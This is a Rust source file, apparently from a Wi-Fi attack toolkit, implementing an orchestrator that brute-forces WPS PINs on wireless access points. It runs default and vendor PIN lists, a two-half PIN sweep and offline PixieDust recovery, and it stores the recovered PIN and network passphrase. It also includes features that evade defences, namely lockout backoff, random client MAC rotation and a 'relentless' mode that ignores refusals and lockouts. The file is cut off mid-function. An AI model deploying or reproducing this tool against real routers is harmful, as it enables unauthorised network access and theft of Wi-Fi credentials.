//! `WpsCampaign`: the Focus-facing WPS PIN brute-force orchestrator
//! (`campaigns/pin.py`).
//!
//! Drives the two-halves (4+3+checksum) PIN sweep: COMMON/default PINs, then
//! the first-half sweep until the AP answers M5, then the second-half sweep
//! until SUCCESS. Owns the `.run` resume state, lock detection + adaptive
//! backoff, rate-limit refusal bail, lost-reply retry, offline PixieDust
//! recovery, progress/ETA helpers and the relentless-mode retry policy.
//!
//! Typed differences from the baseline (plan §41.9):
//! - the baseline's asyncio loop becomes the blocking [`Campaign::loop_body`]
//!   on the campaign's worker thread (ADR-0002: no async runtime); PixieDust's
//!   process-pool offload collapses to one detached std thread polled with
//!   [`WpsCampaign::with_pixie_poll`] against the stop flag — a Stop abandons
//!   the search without joining it (the pool-kill path has no thread
//!   equivalent; process workers are not spawned by this port);
//! - the baseline's subclass-override seams (`_try`, `_run_pixie`,
//!   `_handle_lock`, `_beacon_locked`, patched `recover_pin`,
//!   `known_pins.known_pins_for`, `random_client_mac`, `_RELENTLESS_PAUSE_S`,
//!   `_SOFT_PROBE_SEC`, `_PIXIE_POLL`, `Config.captures_dir`) become builder
//!   methods: [`WpsCampaign::with_try`], [`WpsCampaign::with_pixie_search`],
//!   [`WpsCampaign::with_recover_pin`], [`WpsCampaign::with_handle_lock`],
//!   [`WpsCampaign::with_beacon_locked`], [`WpsCampaign::with_known_pins`],
//!   [`WpsCampaign::with_mac_generator`], [`WpsCampaign::with_relentless_pause`],
//!   [`WpsCampaign::with_soft_probe`], [`WpsCampaign::with_pixie_poll`],
//!   [`WpsCampaign::with_state_dir`];
//! - `status_under_card`, `status_headlines` and `wps_status_markup` stay with
//!   the TUI layer (Phase 11): the campaign exposes the same data through
//!   [`WpsCampaign::state`], [`WpsCampaign::status`], [`WpsCampaign::lock_kind`],
//!   [`WpsCampaign::lock_remaining_seconds`], [`WpsCampaign::eta_seconds`] and
//!   [`WpsCampaign::fail_reason`], while the pure progress helpers
//!   ([`run_progress_line`], [`load_run_state`], [`fmt_eta`],
//!   [`compact_count`]) live here;
//! - the baseline's `pause()`/`resume()` (never called outside its own loop in
//!   the live tree) is not part of the [`Campaign`] trait and has no caller in
//!   this port;
//! - the baseline constructor loads state eagerly and logs resume lines via
//!   the injected log callback; here construction has no log sink yet, so the
//!   resume lines are queued and flushed at the start of `loop_body` (same
//!   order, before the lease line);
//! - `attempt_delay` / max lock wait / state transitions keep the live
//!   numeric types; timestamps use `f64` UNIX seconds like the baseline's
//!   `time.time()`.

use std::io;
use std::path::{Path, PathBuf};
use std::sync::Arc;
use std::sync::atomic::Ordering;
use std::sync::mpsc::{self, RecvTimeoutError};
use std::thread::{self, JoinHandle};
use std::time::{Duration, Instant, SystemTime, UNIX_EPOCH};

use wifit3_protocol::mac::{random_client_mac, str_to_mac};
use wifit3_protocol::wsc::{WPS_REQ_REGISTRAR, wps_assoc_ie};
use wifit3_storage::Config;
use wifit3_types::models::AccessPoint;
use wifit3_types::newtypes::{Bssid, Channel};
use wifit3_wireless::radio::{LeaseSpec, RadioArray, RadioLease};
use wifit3_wireless::station::{
    AssocState, Association, AssociationBuilder, LiveTransport, WlanTransport,
};

use crate::campaign::{Campaign, CampaignContext};
use crate::wps::{
    AttemptOutcome, COMMON_PINS, EMPTY_PIN_LABEL, LockTracker, PinResult, PixieBundle, PixieResult,
    WpsRegistrar, config_error_name, full_pin, known_pins_for, recover_pin, split_pin,
};

/// Checkpoint the `.run` file every N attempts (`_SAVE_EVERY`).
pub const SAVE_EVERY: usize = 16;
/// Retries of a silent (lost-reply) attempt before conceding (`_MAX_TIMEOUT_RETRIES`).
pub const MAX_TIMEOUT_RETRIES: usize = 8;
/// Consecutive refusals (disassoc / identity-stall) before giving up (`_REFUSAL_BAIL`).
pub const REFUSAL_BAIL: usize = 3;
/// Consecutive zero-progress lock cycles before bailing (`_MAX_LOCKS_NO_PROGRESS`).
pub const MAX_LOCKS_NO_PROGRESS: usize = 5;
/// Seconds between Stop checks while the PixieDust search runs (`_PIXIE_POLL`).
pub const PIXIE_POLL: Duration = Duration::from_millis(200);
/// Short pause after a no-progress event in relentless mode (`_RELENTLESS_PAUSE_S`).
pub const RELENTLESS_PAUSE: Duration = Duration::from_secs(3);
/// First soft-lock probe window on an AP with no measured lock yet (`_SOFT_PROBE_SEC`).
pub const SOFT_PROBE_SEC: Duration = Duration::from_secs(30);
/// The baseline's `Association.associate()` default retry budget.
const ASSOC_ATTEMPTS: usize = 5;

/// The resume state persisted in the `.run` file (`CampaignState`).
#[derive(Debug, Clone, PartialEq)]
pub struct CampaignState {
    pub bssid: String,
    pub ssid: String,
    /// `common | first_half | second_half | done | verify | failed`.
    pub phase: String,
    pub common_index: usize,
    pub p1_index: usize,
    pub p2_index: usize,
    pub first_half: Option<String>,
    /// The middle-3 of the (4+3+checksum) PIN.
    pub skip_middle: Option<String>,
    /// First-halves the AP already ruled out (M4 `first_half_wrong`).
    pub dead_first_halves: Vec<String>,
    pub found_pin: Option<String>,
    pub found_psk: Option<String>,
    /// Sessions started (including rate-limited no-ops).
    pub attempts: usize,
    /// Attempts that actually reached the M4 answer (M5/NACK).
    pub tested: usize,
    pub updated: f64,
}

impl Default for CampaignState {
    fn default() -> Self {
        Self {
            bssid: String::new(),
            ssid: String::new(),
            phase: "common".to_string(),
            common_index: 0,
            p1_index: 0,
            p2_index: 0,
            first_half: None,
            skip_middle: None,
            dead_first_halves: Vec::new(),
            found_pin: None,
            found_psk: None,
            attempts: 0,
            tested: 0,
            updated: 0.0,
        }
    }
}

impl CampaignState {
    /// Build a state with `bssid` and every other field at its default.
    pub fn for_bssid(bssid: impl Into<String>) -> Self {
        Self { bssid: bssid.into(), ..Self::default() }
    }

    /// Serialize to the baseline's `asdict` JSON shape (all fields present,
    /// `None` as `null`, indented by the caller).
    pub fn to_json(&self) -> serde_json::Value {
        serde_json::json!({
            "bssid": self.bssid,
            "ssid": self.ssid,
            "phase": self.phase,
            "common_index": self.common_index,
            "p1_index": self.p1_index,
            "p2_index": self.p2_index,
            "first_half": self.first_half,
            "skip_middle": self.skip_middle,
            "dead_first_halves": self.dead_first_halves,
            "found_pin": self.found_pin,
            "found_psk": self.found_psk,
            "attempts": self.attempts,
            "tested": self.tested,
            "updated": self.updated,
        })
    }

    /// Parse one JSON state object, ignoring unknown keys and applying the
    /// dataclass defaults to missing ones (`bssid` is required). Wrong value
    /// types are rejected (the typed counterpart of a load exception).
    pub fn from_json(value: &serde_json::Value) -> Option<Self> {
        Self::from_json_with_bssid(value, None)
    }

    /// `from_json` with the baseline resume path's `data.setdefault("bssid",
    /// bssid)`: a state file that predates the `bssid` field still loads under
    /// the campaign's own BSSID.
    fn from_json_with_bssid(
        value: &serde_json::Value,
        default_bssid: Option<&str>,
    ) -> Option<Self> {
        let object = value.as_object()?;
        let bssid = match object.get("bssid") {
            Some(serde_json::Value::String(text)) => text.clone(),
            None => default_bssid?.to_string(),
            Some(_) => return None,
        };
        let mut state = Self::for_bssid(bssid);
        state.ssid = json_string(object, "ssid")?.unwrap_or_default();
        state.phase = json_string(object, "phase")?.unwrap_or_else(|| "common".to_string());
        state.common_index = json_usize(object, "common_index")?.unwrap_or(0);
        state.p1_index = json_usize(object, "p1_index")?.unwrap_or(0);
        state.p2_index = json_usize(object, "p2_index")?.unwrap_or(0);
        state.first_half = json_string(object, "first_half")?;
        state.skip_middle = json_string(object, "skip_middle")?;
        state.dead_first_halves = match object.get("dead_first_halves") {
            None | Some(serde_json::Value::Null) => Vec::new(),
            Some(serde_json::Value::Array(items)) => {
                let mut halves = Vec::with_capacity(items.len());
                for item in items {
                    halves.push(item.as_str()?.to_string());
                }
                halves
            }
            Some(_) => return None,
        };
        state.found_pin = json_string(object, "found_pin")?;
        state.found_psk = json_string(object, "found_psk")?;
        state.attempts = json_usize(object, "attempts")?.unwrap_or(0);
        state.tested = json_usize(object, "tested")?.unwrap_or(0);
        state.updated = match object.get("updated") {
            None | Some(serde_json::Value::Null) => 0.0,
            Some(value) => value.as_f64()?,
        };
        Some(state)
    }
}

fn json_string(
    object: &serde_json::Map<String, serde_json::Value>,
    key: &str,
) -> Option<Option<String>> {
    match object.get(key) {
        None | Some(serde_json::Value::Null) => Some(None),
        Some(serde_json::Value::String(text)) => Some(Some(text.clone())),
        Some(_) => None,
    }
}

fn json_usize(
    object: &serde_json::Map<String, serde_json::Value>,
    key: &str,
) -> Option<Option<usize>> {
    match object.get(key) {
        None | Some(serde_json::Value::Null) => Some(None),
        Some(value) => Some(Some(value.as_u64()? as usize)),
    }
}

/// Tunables for one WPS PIN sweep (`WpsInput`), produced by the launch modal
/// and persisted in `Config`.
///
/// `relentless` is the headline option: the sweep never gives up — it ignores
/// the refusal bail, the lockout give-up and even keyspace exhaustion (it
/// wraps and re-sweeps from the top) until the user stops it. A *successful*
/// crack still ends the campaign. `attempt_delay` paces attempts;
/// `max_lock_wait` caps how long a single lockout wait may grow.
#[derive(Debug, Clone, Copy, PartialEq)]
pub struct WpsInput {
    pub relentless: bool,
    /// Seconds to sleep between attempts (0 = no extra pacing).
    pub attempt_delay: f64,
    /// Cap (seconds) for one lock backoff wait.
    pub max_lock_wait: f64,
}

impl Default for WpsInput {
    fn default() -> Self {
        Self { relentless: false, attempt_delay: 0.0, max_lock_wait: 360.0 }
    }
}

/// The baseline's `_state_path`: the `.run` filename for one BSSID.
pub fn state_path(state_dir: &Path, bssid: &str) -> PathBuf {
    state_dir.join(wifit3_storage::wps_run_state_name(bssid))
}

/// Read the on-disk `.run` resume state for a BSSID (no side effects), or
/// `None` when missing or corrupt (`load_run_state`).
pub fn load_run_state(state_dir: impl AsRef<Path>, bssid: &str) -> Option<CampaignState> {
    parse_state_file(&state_path(state_dir.as_ref(), bssid), None).ok().flatten()
}

fn parse_state_file(
    path: &Path,
    default_bssid: Option<&str>,
) -> Result<Option<CampaignState>, String> {
    if !path.exists() {
        return Ok(None);
    }
    let text = std::fs::read_to_string(path).map_err(|error| error.to_string())?;
    let value: serde_json::Value =
        serde_json::from_str(&text).map_err(|error| error.to_string())?;
    CampaignState::from_json_with_bssid(&value, default_bssid)
        .map(Some)
        .ok_or_else(|| "invalid campaign state".to_string())
}

fn fresh_state(bssid: &str, target: &AccessPoint) -> CampaignState {
    let mut state = CampaignState::for_bssid(bssid);
    state.ssid = target.ssid.clone().unwrap_or_default();
    state
}

fn load_initial_state(
    state_dir: &Path,
    bssid: &str,
    target: &AccessPoint,
) -> (CampaignState, Vec<String>) {
    let path = state_path(state_dir, bssid);
    match parse_state_file(&path, Some(bssid)) {
        Ok(Some(state)) => {
            let mut logs = Vec::new();
            if let Some(pin) = &state.found_pin {
                let shown = if pin.is_empty() { EMPTY_PIN_LABEL } else { pin.as_str() };
                logs.push(format!(
                    "resumed campaign: previously recovered PIN [black bold on cyan] {shown} [/black bold on cyan]"
                ));
            } else if let Some(half) = state.first_half.as_deref().filter(|half| !half.is_empty()) {
                logs.push(format!(
                    "resumed campaign: [cyan]{}[/cyan]/11,000 pins, [cyan bold]{half}[/cyan bold][bold]????[/bold]",
                    thousands(state.tested)
                ));
            } else {
                logs.push(format!(
                    "resumed campaign: [cyan]{}[/cyan]/11,000 pins",
                    thousands(state.tested)
                ));
            }
            (state, logs)
        }
        Ok(None) => (fresh_state(bssid, target), Vec::new()),
        Err(error) => {
            tracing::warn!("WPS state load failed ({}); starting fresh", error);
            (fresh_state(bssid, target), Vec::new())
        }
    }
}

fn thousands(value: usize) -> String {
    let digits = value.to_string();
    let mut out = String::with_capacity(digits.len() + digits.len() / 3);
    for (index, character) in digits.chars().enumerate() {
        if index > 0 && (digits.len() - index) % 3 == 0 {
            out.push(',');
        }
        out.push(character);
    }
    out
}

/// One-line WPS-PIN sweep progress (rich markup) for the Focus history, or
/// `None` (`run_progress_line`).
pub fn run_progress_line(state: &CampaignState) -> Option<String> {
    if state.found_pin.is_some() {
        return None; // the _wps_pin.txt row already reports the win
    }
    if state.phase == "failed" {
        return Some(format!(
            "[bold]WPS PIN[/bold] sweep [red]exhausted[/red] [dim]({} tried · not found)[/dim]",
            thousands(state.tested)
        ));
    }
    if state.phase == "second_half" {
        if let Some(first_half) = state.first_half.as_deref().filter(|half| !half.is_empty()) {
            return Some(format!(
                "[bold]WPS PIN[/bold] sweep: [cyan]{}[/cyan]/1k [dim](first half [green]{first_half}[/green] locked)[/dim]",
                state.p2_index
            ));
        }
    }
    Some(format!(
        "[bold]WPS PIN[/bold] sweep: [cyan]{}[/cyan]/11k [dim](auto-resumes)[/dim]",
        thousands(state.tested)
    ))
}

/// Format an ETA in seconds (`_fmt_eta`): `?`, `Ns`, `Nm` or `N.Nh`.
pub fn fmt_eta(secs: Option<f64>) -> String {
    let Some(secs) = secs else {
        return "?".to_string();
    };
    if secs < 60.0 {
        return format!("{}s", secs.trunc() as i64);
    }
    if secs < 3600.0 {
        return format!("{}m", (secs / 60.0).trunc() as i64);
    }
    format!("{:.1}h", secs / 3600.0)
}

/// Width-bounded counter (`_compact_count`): 0..999 verbatim, then 1.5k / 15k.
pub fn compact_count(n: usize) -> String {
    if n < 1000 {
        return n.to_string();
    }
    if n < 10_000 {
        return format!("{:.1}k", n as f64 / 1000.0);
    }
    format!("{}k", n / 1000)
}

/// The injectable per-PIN attempt seam (the baseline's overridden `_try`):
/// receives the current state, the relentless sweep cycle and the PIN.
pub type PinAttemptFn = Box<dyn FnMut(&CampaignState, usize, &str) -> AttemptOutcome + Send>;

/// The injectable PixieDust search seam (the baseline's overridden `_run_pixie`).
pub type PixieSearchFn = Box<dyn FnMut(&PixieBundle) -> PixieResult + Send>;

/// The injectable lock handler seam (the baseline's overridden `_handle_lock`).
pub type HandleLockFn = Box<dyn FnMut(&mut LockTracker, bool, bool) + Send>;

type KnownPinsFn = Arc<dyn Fn(&str) -> Vec<String> + Send + Sync>;

fn duration_from_secs(secs: f64) -> Duration {
    Duration::try_from_secs_f64(secs).unwrap_or(Duration::ZERO)
}

fn now_seconds() -> f64 {
    SystemTime::now().duration_since(UNIX_EPOCH).map(|elapsed| elapsed.as_secs_f64()).unwrap_or(0.0)
}

fn hex_mac(mac: &[u8; 6]) -> String {
    mac.iter().map(|byte| format!("{byte:02x}")).collect()
}

fn dedup_common(oui_pins: Vec<String>) -> Vec<String> {
    let mut combined: Vec<String> = Vec::with_capacity(oui_pins.len() + COMMON_PINS.len());
    for pin in oui_pins {
        if !combined.contains(&pin) {
            combined.push(pin);
        }
    }
    for pin in COMMON_PINS {
        let pin = (*pin).to_string();
        if !combined.contains(&pin) {
            combined.push(pin);
        }
    }
    combined
}

/// The WPS PIN brute-force campaign.
pub struct WpsCampaign {
    array: Box<dyn RadioArray + Send>,
    target: AccessPoint,
    bssid: String,
    channel: Channel,
    association_builder: AssociationBuilder,
    state_dir: PathBuf,
    wps: WpsInput,
    attempt_delay: Duration,
    sweep_cycle: usize,

    our_mac: [u8; 6],
    wsc_2_0: bool,
    assoc: Option<Box<dyn Association>>,
    transport: Option<WlanTransport>,
    lease: Option<Box<dyn RadioLease + Send>>,
    tx_ack: bool,
    ack_resends: usize,
    ap_ever_acked: bool,
    lock: LockTracker,

    state: CampaignState,
    status: String,
    attempt_ewma: f64,
    last_attempt_sig: Option<(String, PinResult)>,

    lock_kind: Option<String>,
    lock_end_at: Option<Instant>,
    consecutive_locks_no_progress: usize,

    oui_pin_count: usize,
    common_pins: Vec<String>,

    ap_sends_nacks: bool,
    timeout_retries: usize,
    consecutive_refusals: usize,
    fail_reason: Option<String>,
    last_logged_pin: Option<String>,
    pixie_tried: bool,
    pixie_worker: Option<JoinHandle<()>>,

    try_fn: Option<PinAttemptFn>,
    pixie_search: Option<PixieSearchFn>,
    recover_pin: Arc<dyn Fn(&PixieBundle) -> PixieResult + Send + Sync>,
    handle_lock_fn: Option<HandleLockFn>,
    beacon_locked_fn: Option<Box<dyn FnMut() -> bool + Send>>,
    known_pins_fn: KnownPinsFn,
    mac_generator: Box<dyn FnMut() -> [u8; 6] + Send>,
    relentless_pause: Duration,
    soft_probe: Duration,
    pixie_poll: Duration,
    pending_logs: Vec<String>,
}

impl WpsCampaign {
    /// Build the campaign against one AP. The lease is taken when
    /// `loop_body` runs; the association exchange is built through the
    /// injectable [`AssociationBuilder`] (the baseline's `Association(...)`
    /// constructor call).
    pub fn new(
        array: Box<dyn RadioArray + Send>,
        target: AccessPoint,
        association_builder: AssociationBuilder,
    ) -> Self {
        let bssid = target.bssid.to_string().to_lowercase();
        let state_dir = PathBuf::from(Config::default().captures_dir);
        let (state, pending_logs) = load_initial_state(&state_dir, &bssid, &target);
        let wps = WpsInput::default();
        let known_pins_fn: KnownPinsFn = Arc::new(known_pins_for);
        let oui_pins = (known_pins_fn)(&bssid);
        let oui_pin_count = oui_pins.len();
        let common_pins = dedup_common(oui_pins);
        let our_mac = random_client_mac().expect("random client mac");
        Self {
            array,
            channel: target.channel,
            wsc_2_0: target.wps_version.as_deref() == Some("2.0"),
            bssid,
            target,
            association_builder,
            state_dir,
            wps,
            attempt_delay: duration_from_secs(wps.attempt_delay),
            sweep_cycle: 0,
            our_mac,
            assoc: None,
            transport: None,
            lease: None,
            tx_ack: true,
            ack_resends: 1,
            ap_ever_acked: false,
            lock: LockTracker::new(30.0, wps.max_lock_wait, 60.0),
            state,
            status: "idle".to_string(),
            attempt_ewma: 0.5,
            last_attempt_sig: None,
            lock_kind: None,
            lock_end_at: None,
            consecutive_locks_no_progress: 0,
            oui_pin_count,
            common_pins,
            ap_sends_nacks: false,
            timeout_retries: 0,
            consecutive_refusals: 0,
            fail_reason: None,
            last_logged_pin: None,
            pixie_tried: false,
            pixie_worker: None,
            try_fn: None,
            pixie_search: None,
            recover_pin: Arc::new(recover_pin),
            handle_lock_fn: None,
            beacon_locked_fn: None,
            known_pins_fn,
            mac_generator: Box::new(|| random_client_mac().expect("random client mac")),
            relentless_pause: RELENTLESS_PAUSE,
            soft_probe: SOFT_PROBE_SEC,
            pixie_poll: PIXIE_POLL,
            pending_logs,
        }
    }

    /// Override the writes directory (the baseline's patched
    /// `Config.captures_dir`); reloads the `.run` state from there.
    pub fn with_state_dir(mut self, state_dir: impl Into<PathBuf>) -> Self {
        self.state_dir = state_dir.into();
        let (state, pending_logs) = load_initial_state(&self.state_dir, &self.bssid, &self.target);
        self.state = state;
        self.pending_logs = pending_logs;
        self
    }

    /// Override the sweep tunables (`WpsInput`).
    pub fn with_wps_input(mut self, wps: WpsInput) -> Self {
        self.wps = wps;
        self.attempt_delay = duration_from_secs(wps.attempt_delay);
        self.lock.max_wait = wps.max_lock_wait;
        self
    }

    /// Inject the per-PIN attempt seam (tests); the default drives the live
    /// association + [`WpsRegistrar`] exchange.
    pub fn with_try<F>(mut self, attempt: F) -> Self
    where
        F: FnMut(&CampaignState, usize, &str) -> AttemptOutcome + Send + 'static,
    {
        self.try_fn = Some(Box::new(attempt));
        self
    }

    /// Inject the whole PixieDust search seam (tests); the default runs
    /// `recover_pin` on a detached thread polled against the stop flag.
    pub fn with_pixie_search<F>(mut self, search: F) -> Self
    where
        F: FnMut(&PixieBundle) -> PixieResult + Send + 'static,
    {
        self.pixie_search = Some(Box::new(search));
        self
    }

    /// Inject the offline recovery function (`recover_pin` seam).
    pub fn with_recover_pin<F>(mut self, recover: F) -> Self
    where
        F: Fn(&PixieBundle) -> PixieResult + Send + Sync + 'static,
    {
        self.recover_pin = Arc::new(recover);
        self
    }

    /// Inject the lock handler seam (tests).
    pub fn with_handle_lock<F>(mut self, handler: F) -> Self
    where
        F: FnMut(&mut LockTracker, bool, bool) + Send + 'static,
    {
        self.handle_lock_fn = Some(Box::new(handler));
        self
    }

    /// Inject the beacon-lock probe seam (tests).
    pub fn with_beacon_locked<F>(mut self, beacon: F) -> Self
    where
        F: FnMut() -> bool + Send + 'static,
    {
        self.beacon_locked_fn = Some(Box::new(beacon));
        self
    }

    /// Override the BSSID-derived default PIN lookup (`known_pins_for` seam).
    pub fn with_known_pins<F>(mut self, known: F) -> Self
    where
        F: Fn(&str) -> Vec<String> + Send + Sync + 'static,
    {
        self.known_pins_fn = Arc::new(known);
        self.reseed_known_pins();
        self
    }

    /// Override the random client-MAC generator (`random_client_mac` seam).
    pub fn with_mac_generator<F>(mut self, generator: F) -> Self
    where
        F: FnMut() -> [u8; 6] + Send + 'static,
    {
        self.mac_generator = Box::new(generator);
        self
    }

    /// Fixed client MAC override (the baseline's `our_mac` kwarg).
    pub fn with_our_mac(mut self, our_mac: [u8; 6]) -> Self {
        self.our_mac = our_mac;
        self
    }

    /// Arm/disable TX-ACK tracking on the lease and registrar.
    pub fn with_tx_ack(mut self, tx_ack: bool) -> Self {
        self.tx_ack = tx_ack;
        self
    }

    /// Max resends of an un-ACKed M-frame.
    pub fn with_ack_resends(mut self, resends: usize) -> Self {
        self.ack_resends = resends;
        self
    }

    /// Override the relentless no-progress pause (`_RELENTLESS_PAUSE_S`).
    pub fn with_relentless_pause(mut self, pause: Duration) -> Self {
        self.relentless_pause = pause;
        self
    }

    /// Override the first soft-lock probe window (`_SOFT_PROBE_SEC`).
    pub fn with_soft_probe(mut self, probe: Duration) -> Self {
        self.soft_probe = probe;
        self
    }

    /// Override the PixieDust stop-poll interval (`_PIXIE_POLL`).
    pub fn with_pixie_poll(mut self, poll: Duration) -> Self {
        self.pixie_poll = poll;
        self
    }

    fn reseed_known_pins(&mut self) {
        let oui_pins = (self.known_pins_fn)(&self.bssid);
        self.oui_pin_count = oui_pins.len();
        self.common_pins = dedup_common(oui_pins);
    }

    /// The persisted resume state (live copy).
    pub fn state(&self) -> &CampaignState {
        &self.state
    }

    /// `idle | running | paused | locked | found | failed | error`.
    pub fn status(&self) -> &str {
        &self.status
    }

    /// `"hard"` / `"soft"` while a lock wait is active, else `None`.
    pub fn lock_kind(&self) -> Option<&str> {
        self.lock_kind.as_deref()
    }

    /// Seconds remaining on the current backoff (0 if not locked).
    pub fn lock_remaining_seconds(&self) -> f64 {
        self.lock_end_at
            .map(|end| end.saturating_duration_since(Instant::now()).as_secs_f64())
            .unwrap_or(0.0)
    }

    /// Rough worst-case remaining time at the current rate (`eta_seconds`).
    pub fn eta_seconds(&self) -> f64 {
        let state = &self.state;
        let remaining: i64 = match state.phase.as_str() {
            "first_half" => 10_000 - state.p1_index as i64 + 1_000,
            "second_half" => 1_000 - state.p2_index as i64,
            "common" => self.common_pins.len() as i64 - state.common_index as i64 + 10_000 + 1_000,
            _ => return 0.0,
        };
        remaining as f64 * self.attempt_ewma
    }

    /// The terse give-up reason, once the sweep failed.
    pub fn fail_reason(&self) -> Option<&str> {
        self.fail_reason.as_deref()
    }

    /// Relentless-mode keyspace wraps so far (in-memory; cosmetic).
    pub fn sweep_cycle(&self) -> usize {
        self.sweep_cycle
    }

    /// The client MAC in play.
    pub fn our_mac(&self) -> [u8; 6] {
        self.our_mac
    }

    // ---- persistence --------------------------------------------------------

    fn save_state(&mut self) {
        self.state.updated = now_seconds();
        let path = state_path(&self.state_dir, &self.bssid);
        let text = match serde_json::to_string_pretty(&self.state.to_json()) {
            Ok(text) => text,
            Err(error) => {
                tracing::warn!("WPS state save failed: {}", error);
                return;
            }
        };
        let result = (|| -> io::Result<()> {
            if let Some(parent) = path.parent() {
                std::fs::create_dir_all(parent)?;
            }
            std::fs::write(&path, text)
        })();
        if let Err(error) = result {
            tracing::warn!("WPS state save failed: {}", error);
        }
    }

    // ---- sweep helpers -----------------------------------------------------

    fn reset_session(&mut self) {
        if let Some(lease) = self.lease.as_mut() {
            if let Some(transport) = self.transport.as_mut() {
                transport.stop(lease.interface());
            }
        }
        if let Some(assoc) = self.assoc.as_mut() {
            assoc.stop();
        }
        self.assoc = None;
        self.transport = None;
        self.last_attempt_sig = None;
    }

    fn ensure_session(&mut self) -> bool {
        if self.assoc.is_none() {
            let rotated = self
                .lease
                .as_ref()
                .and_then(|lease| lease.active_monitor_mac())
                .is_some_and(|mac| mac != self.our_mac);
            if rotated {
                if let Some(lease) = self.lease.as_mut() {
                    let _ = lease.enter_active_monitor(self.our_mac);
                }
                if let Some(mac) = self.lease.as_ref().and_then(|lease| lease.active_monitor_mac())
                {
                    self.our_mac = mac;
                }
            }
            let trailer = wps_assoc_ie(WPS_REQ_REGISTRAR, self.wsc_2_0);
            let our_mac = self.our_mac;
            let Some(lease) = self.lease.as_mut() else {
                return false;
            };
            let mut assoc = (self.association_builder)(lease.interface(), our_mac);
            assoc.set_assoc_trailer_ies(&trailer);
            assoc.start();
            let mut transport =
                WlanTransport::new(str_to_mac(&self.bssid).unwrap_or([0u8; 6]), our_mac);
            if let Some(lease) = self.lease.as_mut() {
                transport.start(lease.interface());
            }
            self.assoc = Some(assoc);
            self.transport = Some(transport);
        }
        let associated =
            self.assoc.as_ref().is_some_and(|assoc| assoc.state() == AssocState::Associated);
        if associated {
            return true;
        }
        self.assoc.as_mut().is_some_and(|assoc| assoc.associate(ASSOC_ATTEMPTS))
    }

    /// One PIN attempt on a FRESH association (`_try`).
    fn attempt(&mut self, pin: &str, cx: &mut CampaignContext) -> AttemptOutcome {
        if self.try_fn.is_some() {
            let WpsCampaign { try_fn, state, sweep_cycle, .. } = self;
            let attempt = try_fn.as_mut().expect("checked");
            return attempt(state, *sweep_cycle, pin);
        }
        self.live_try_pin(pin, cx)
    }

    fn live_try_pin(&mut self, pin: &str, cx: &mut CampaignContext) -> AttemptOutcome {
        if !self.ensure_session() {
            return AttemptOutcome {
                result: PinResult::ProtoError,
                pin: pin.to_string(),
                detail: "assoc failed".to_string(),
                ..AttemptOutcome::default()
            };
        }
        let bssid = str_to_mac(&self.bssid).unwrap_or([0u8; 6]);
        let stop = cx.stop_signal();
        let outcome = match (self.lease.as_mut(), self.transport.as_mut()) {
            (Some(lease), Some(transport)) => {
                transport.drain();
                let mut registrar = WpsRegistrar::new(
                    LiveTransport::new(transport, lease.interface()),
                    &bssid,
                    &self.our_mac,
                    self.channel.get(),
                    self.wsc_2_0,
                )
                .with_tx_ack(self.tx_ack, if self.tx_ack { self.ack_resends } else { 0 })
                .with_should_stop(move || stop.load(Ordering::SeqCst));
                registrar.try_pin(pin)
            }
            _ => AttemptOutcome {
                result: PinResult::ProtoError,
                pin: pin.to_string(),
                detail: "assoc failed".to_string(),
                ..AttemptOutcome::default()
            },
        };
        self.reset_session();
        outcome
    }

    fn rotate_mac(&mut self) {
        self.reset_session();
        let old = self.our_mac;
        self.our_mac = (self.mac_generator)();
        tracing::debug!("WPS rotated MAC {} -> {}", hex_mac(&old), hex_mac(&self.our_mac));
    }

    /// The next candidate per the current phase, or `None` when exhausted.
    fn next_pin(&mut self) -> Option<String> {
        if self.state.phase == "verify" {
            return self.state.found_pin.clone();
        }
        if self.state.phase == "common" {
            while self.state.common_index < self.common_pins.len() {
                let candidate = &self.common_pins[self.state.common_index];
                let first4 = candidate.get(..4).unwrap_or(candidate);
                if self.state.dead_first_halves.iter().any(|half| half == first4) {
                    self.state.common_index += 1;
                    continue;
                }
                return Some(candidate.clone());
            }
            self.state.phase = "first_half".to_string();
        }
        if self.state.phase == "first_half" {
            while self.state.p1_index < 10_000 {
                let first4 = format!("{:04}", self.state.p1_index);
                if self.state.dead_first_halves.iter().any(|half| half == &first4) {
                    self.state.p1_index += 1;
                    continue;
                }
                return Some(full_pin(&first4, "000"));
            }
            self.state.phase = "failed".to_string();
            return None;
        }
        if self.state.phase == "second_half" && self.state.first_half.is_some() {
            let first_half = self.state.first_half.clone().unwrap_or_default();
            while self.state.p2_index < 1_000 {
                let middle = format!("{:03}", self.state.p2_index);
                if self.state.skip_middle.as_deref() == Some(middle.as_str()) {
                    self.state.p2_index += 1;
                    continue;
                }
                return Some(full_pin(&first_half, &middle));
            }
            self.state.phase = "failed".to_string();
            return None;
        }
        None
    }

    fn restart_sweep(&mut self) {
        self.state.phase = "common".to_string();
        self.state.common_index = 0;
        self.state.p1_index = 0;
        self.state.p2_index = 0;
        self.state.first_half = None;
        self.state.skip_middle = None;
        self.state.dead_first_halves.clear();
        self.save_state();
    }

    fn apply_outcome(&mut self, pin: &str, out: &AttemptOutcome, cx: &mut CampaignContext) {
        if out.config_error == Some(15) {
            self.lock.note_setup_locked();
            return;
        }
        if matches!(out.result, PinResult::ProtoError | PinResult::Timeout) {
            self.lock.note_reject_before_pin_answer();
            return;
        }
        self.state.tested += 1;
        self.lock.note_progress();
        self.consecutive_locks_no_progress = 0;
        if self.state.phase == "verify" {
            self.apply_verify_outcome(pin, out, cx);
            return;
        }
        if out.result == PinResult::Success {
            self.state.found_pin = Some(pin.to_string());
            self.state.found_psk = out.psk.clone();
            self.state.phase = "done".to_string();
        } else if out.first_half_ok() {
            if self.state.phase != "second_half" {
                let (first, _) = split_pin(pin);
                self.state.first_half = Some(first);
                self.state.phase = "second_half".to_string();
                self.state.p2_index = 0;
                self.state.skip_middle = pin.get(4..7).map(str::to_string);
            } else {
                self.state.p2_index += 1;
            }
        } else if out.result == PinResult::FirstHalfWrong {
            let first4 = pin.get(..4).unwrap_or(pin).to_string();
            match self.state.phase.as_str() {
                "common" => {
                    if !self.state.dead_first_halves.contains(&first4) {
                        self.state.dead_first_halves.push(first4);
                    }
                    self.state.common_index += 1;
                }
                "first_half" => self.state.p1_index += 1,
                "second_half" => {
                    if !self.state.dead_first_halves.contains(&first4) {
                        self.state.dead_first_halves.push(first4);
                    }
                    self.state.first_half = None;
                    self.state.skip_middle = None;
                    self.state.p2_index = 0;
                    self.state.phase = "common".to_string();
                }
                _ => {}
            }
        }
    }

    fn apply_verify_outcome(&mut self, pin: &str, out: &AttemptOutcome, cx: &mut CampaignContext) {
        if out.result == PinResult::Success {
            let new_psk = out.psk.clone().unwrap_or_default();
            let old_psk = self.state.found_psk.clone().unwrap_or_default();
